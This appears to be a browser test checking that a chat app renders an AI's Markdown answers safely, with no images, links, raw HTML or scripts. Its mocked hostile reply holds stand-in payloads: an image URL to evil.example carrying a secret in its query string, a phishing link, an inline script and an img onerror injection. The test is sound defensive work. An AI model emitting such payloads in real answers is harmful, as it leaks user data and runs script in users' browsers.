// Claude's answers are shown safely: no images, no links, no raw HTML, no scripts.
// The /chat answer is mocked with a hostile one, so this test costs nothing and writes nothing.
import path from 'node:path'
import { BASE, SHOTS_DIR, createChecker, launch, newSession, rememberClientId, unexpectedProblems } from './helpers.mjs'

const { check, finish } = createChecker('Safe Markdown')
const browser = await launch()
const { page, problems } = await newSession(browser)

const attackerRequests = []
page.on('request', (r) => {
  if (/evil\.example/.test(r.url())) attackerRequests.push(r.url())
})

const hostile = [
  'Here you go ![pixel](https://evil.example/pixel.png?q=SECRET) and [click me](https://evil.example/phish) and',
  '<script>window.__pwned = 1</script> <b id="rawhtml">raw bold</b> <img src="https://evil.example/x.png" onerror="window.__pwned = 2">',
  '**Real bold** and a list:',
  '',
  '- one',
  '- two',
  '',
  '_(Answer cut off at the length limit. Ask me to continue.)_',
].join('\n')

await page.route('**/chat', (r) =>
  r.request().method() === 'POST'
    ? r.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({ conversation_id: '11111111-2222-4333-8444-555555555555', title: 'Test', reply: hostile, model: 'x' }),
      })
    : r.continue(),
)

await page.goto(BASE)
await page.getByRole('navigation', { name: 'Pages' }).waitFor({ timeout: 15000 })
await page.getByRole('link', { name: 'Ask AI' }).click()
await page.getByRole('button', { name: 'What is crazing?' }).click()
await page.locator('.chat-markdown').first().waitFor({ timeout: 15000 })
await page.waitForTimeout(500)

const answer = page.locator('.chat-markdown').first()
check('no <img> is rendered', (await answer.locator('img').count()) === 0)
check('no <a> link is rendered', (await answer.locator('a').count()) === 0)
check('the link text stays as plain text', (await answer.innerText()).includes('click me'))
check('no <script> element', (await answer.locator('script').count()) === 0)
check('raw HTML is not rendered as elements', (await page.locator('#rawhtml').count()) === 0)
check('the injected script and onerror did not run', (await page.evaluate(() => window.__pwned)) === undefined)
check('nothing was requested from the attacker site', attackerRequests.length === 0, attackerRequests.join(','))
check('normal Markdown still works (bold, list)', (await answer.locator('strong').count()) >= 1 && (await answer.locator('li').count()) === 2)
check('the cut-off note is shown in italics', (await answer.locator('em').innerText()).includes('Answer cut off'))
await page.screenshot({ path: path.join(SHOTS_DIR, '03_safe_markdown.png') })

const unexpected = unexpectedProblems(problems)
check('no unexpected console errors', unexpected.length === 0, unexpected.join(' | '))
await rememberClientId(page) // at the end, when the id certainly exists
await browser.close()
finish()
